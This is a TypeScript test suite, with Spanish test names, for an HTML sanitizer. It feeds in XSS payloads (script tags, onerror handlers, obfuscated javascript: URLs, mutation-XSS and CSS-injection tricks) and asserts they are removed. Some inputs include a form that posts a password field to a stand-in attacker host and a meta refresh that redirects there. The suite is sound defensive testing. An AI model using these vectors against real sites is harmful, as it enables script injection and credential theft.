import { describe, expect, it } from 'vitest'
import { sanitizeHtml, tokenize, VISOR_ALLOWED_TAGS } from '@/lib/ailab/visor/sanitize'

const kinds = (html: string) => [...new Set(sanitizeHtml(html).removed.map((item) => item.kind))]

const clean = (html: string) => sanitizeHtml(html).html

describe('saneador de HTML (054, FR-5404 y FR-5405)', () => {
  it('quita script, iframe, object y embed con su contenido', () => {
    expect(sanitizeHtml('<p>Hola</p><script>alert(1)</script>')).toEqual({ html: '<p>Hola</p>', removed: [{ kind: 'script', detail: '<script>alert(1)' }] })
    expect(clean('<iframe src="https://atacante.example"></iframe><p>a</p>')).toBe('<p>a</p>')
    expect(clean('<object data="x.swf"><p>respaldo</p></object><embed src="x.swf"><p>b</p>')).toBe('<p>b</p>')
    expect(kinds('<object data="x.swf"></object><embed src="x.swf"><applet code="x"></applet>')).toEqual(['object'])
    expect(kinds('<frameset><frame src="x"></frameset>')).toEqual(['frame'])
  })

  it('quita cada manejador on*, también en mayúsculas o sin comillas', () => {
    expect(sanitizeHtml('<img src="data:image/png;base64,AA" OnError=alert(1) alt="foto">')).toEqual({
      html: '<img src="data:image/png;base64,AA" alt="foto">',
      removed: [{ kind: 'handler', detail: 'onerror="alert(1)"' }],
    })
    expect(clean('<p onclick="x()" onmouseover=\'y()\'>t</p>')).toBe('<p>t</p>')
  })

  it('quita las URL javascript:, vbscript: y data: que no son imagen, aunque estén escondidas', () => {
    for (const href of ['javascript:alert(1)', 'JaVa&#x53;cript:alert(1)', 'jav&#x09;ascript:alert(1)', ' &#14;javascript:alert(1)', 'vbscript:msgbox(1)', 'data:text/html;base64,PHNjcmlwdD4=']) {
      expect(sanitizeHtml(`<a href="${href}">x</a>`), href).toEqual({ html: '<a>x</a>', removed: [expect.objectContaining({ kind: 'url' })] })
    }
  })

  it('deja los enlaces http, https, mailto, tel y relativos, que abren en una ventana nueva que el visor bloquea', () => {
    expect(clean('<a href="https://example.com/a?b=1&amp;c=2">x</a>')).toBe('<a href="https://example.com/a?b=1&amp;c=2" target="_blank" rel="noopener noreferrer">x</a>')
    expect(clean('<a href="#arriba" target="_top">x</a>')).toBe('<a href="#arriba">x</a>')
    expect(kinds('<a href="#arriba" target="_top">x</a>')).toEqual(['attribute'])
  })

  it('quita form y sus atributos de envío, y deja los campos como maqueta', () => {
    const out = sanitizeHtml('<form action="https://atacante.example/robar" method="post"><input type="password" name="clave"><button formaction="https://atacante.example">Entrar</button></form>')
    expect(out.html).toBe('<input type="password" name="clave"><button>Entrar</button>')
    expect(out.removed.map((item) => item.kind)).toEqual(['form', 'form'])
  })

  it('quita meta (también la refresh), base y link', () => {
    expect(sanitizeHtml('<meta http-equiv="refresh" content="0;url=https://atacante.example"><p>x</p>').removed).toEqual([
      { kind: 'meta', detail: '<meta http-equiv="refresh" content="0;url=https://atacante.example">' },
    ])
    expect(kinds('<base href="https://atacante.example/"><link rel="stylesheet" href="https://atacante.example/a.css">')).toEqual(['base', 'link'])
  })

  it('sanea el CSS del <style> y del atributo style', () => {
    const out = sanitizeHtml('<style>@import "https://atacante.example/a.css"; .t{color:red;background:url(https://atacante.example/p.png)}</style><div class="t" style="padding:4px;background:url(//atacante.example/e.gif)">t</div>')
    expect(out.html).toBe('<style>.t{color:red}</style><div class="t" style="padding:4px">t</div>')
    expect(out.removed.map((item) => item.kind)).toEqual(['css-import', 'css-url', 'css-url'])
  })

  it('nadie cierra el <style> desde adentro del CSS', () => {
    expect(clean('<style>.a{content:"</style><script>alert(1)</script>"}</style>')).not.toContain('<script')
    expect(clean('<style>.a::after{content:"<"}</style>')).toBe('<style>.a::after{content:"\\3c "}</style>')
  })

  it('quita svg y math en línea con su contenido', () => {
    expect(sanitizeHtml('<svg><script>alert(1)</script><a xlink:href="javascript:alert(1)"><text>x</text></a></svg><p>y</p>')).toEqual({
      html: '<p>y</p>',
      removed: [{ kind: 'foreign', detail: '<svg>' }],
    })
    expect(sanitizeHtml('<svg onload="alert(1)"/><p>y</p>').html).toBe('<p>y</p>')
    expect(clean('<math><mi>x</mi></math><p>y</p>')).toBe('<p>y</p>')
  })

  it('quita las imágenes externas y las de un tipo que no es imagen', () => {
    expect(sanitizeHtml('<img src="https://atacante.example/pixel.png" alt="p">')).toEqual({
      html: '<img alt="p">',
      removed: [{ kind: 'external', detail: 'src="https://atacante.example/pixel.png"' }],
    })
    expect(kinds('<img src="data:text/html,x">')).toEqual(['url'])
    expect(kinds('<img srcset="https://atacante.example/a.png 2x" src="data:image/gif;base64,R0">')).toEqual(['external'])
    expect(kinds('<input type="image" src="https://atacante.example/b.png">')).toEqual(['attribute', 'external'])
  })

  it('quita lo que no está en la lista permitida y conserva el texto de adentro', () => {
    expect(sanitizeHtml('<mi-widget data-x="1"><marquee>hola</marquee></mi-widget>')).toEqual({
      html: 'hola',
      removed: [
        { kind: 'element', detail: '<mi-widget data-x="1">' },
        { kind: 'element', detail: '<marquee>' },
      ],
    })
    expect(clean('<p contenteditable autofocus draggable="true" data-ok="1" aria-label="x">t</p>')).toBe('<p data-ok="1" aria-label="x">t</p>')
  })

  it('de un documento completo toma el contenido y cuenta lo que dejó', () => {
    const out = sanitizeHtml('<!DOCTYPE html><html><head><title>Hola</title><meta charset="utf-8"></head><body><!-- nota --><h1>Hola</h1></body></html>')
    expect(out.html).toBe('<h1>Hola</h1>')
    expect([...new Set(out.removed.map((item) => item.kind))]).toEqual(['document', 'meta', 'comment'])
  })

  it('escribe de nuevo el HTML mal formado: escapa el texto, cierra comillas y nunca copia el original', () => {
    expect(clean('<p title="a&quot;b>c">1 < 2 & 3 > 2</p')).toBe('<p title="a&quot;b&gt;c">1 &lt; 2 &amp; 3 &gt; 2')
    expect(clean('<b><i>cruzado</b></i>')).toBe('<b><i>cruzado</b></i>')
    expect(clean('<p>sin cerrar <img src="x" onerror="alert(1)"')).toBe('<p>sin cerrar ')
    expect(clean('<<script>script>alert(1)<</script>/script>')).toBe('&lt;/script&gt;')
    expect(clean('<textarea></textarea><script>alert(1)</script></textarea>')).toBe('<textarea></textarea>')
    expect(clean('<textarea><script>alert(1)</script></textarea>')).toBe('<textarea>&lt;script&gt;alert(1)&lt;/script&gt;</textarea>')
  })

  it('cada etiqueta que escribe está en la lista permitida, ningún atributo empieza con on y ninguna URL corre código', () => {
    const nasty = [
      '<IMG SRC=JaVaScRiPt:alert(1)>',
      '<a href="&#106;avascript:alert(1)">x</a>',
      '<div style="width:expression(alert(1))">x</div>',
      '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
      '<table><td><form><input onfocus=alert(1) autofocus>',
      '<details open ontoggle=alert(1)><summary>x</summary></details>',
      '<image src=x onerror=alert(1)>',
      '<select><option>a<style><img src=x onerror=alert(1)></style></select>',
    ].join('')
    const html = clean(nasty)
    const tags = [...html.matchAll(/<(\/?)([a-z0-9-]+)((?:\s[^\s=>]+="[^"]*")*)>/g)]
    expect(tags.map((match) => match[0]).join('')).toBe(html.match(/<[^>]*>/g)!.join(''))
    for (const [, , name, attrs] of tags) {
      expect(VISOR_ALLOWED_TAGS, name).toContain(name)
      for (const [, attr, value] of attrs!.matchAll(/\s([^\s=]+)="([^"]*)"/g)) {
        expect(attr, `${name} ${attr}`).not.toMatch(/^on/)
        if (attr === 'href' || attr === 'src') expect(value, `${name} ${attr}`).not.toMatch(/script:/i)
      }
    }
    expect(html).toContain('<table><td><input>')
    expect(html).toContain('<details open=""><summary>x</summary></details>')
  })

  it('el tokenizador lee comentarios raros y etiquetas de cierre sin nombre como el navegador', () => {
    expect(tokenize('<!-->a<!--->b<!-- c --!>d</>e</ 3>f').map((token) => token.type)).toEqual(['comment', 'text', 'comment', 'text', 'comment', 'text', 'text', 'text'])
  })

  it('sanea 50 KB en 100 ms o menos (SC-5407)', () => {
    const chunk = '<div class="c" style="color:red" onclick="x()"><p>Texto con <a href="javascript:alert(1)">enlace</a> e <img src="https://a.example/p.png" alt="i"></p><script>alert(1)</script></div>\n'
    const input = chunk.repeat(Math.ceil(50_000 / chunk.length)).slice(0, 50_000)
    sanitizeHtml(input)
    const start = performance.now()
    sanitizeHtml(input)
    expect(performance.now() - start).toBeLessThanOrEqual(100)
  })
})
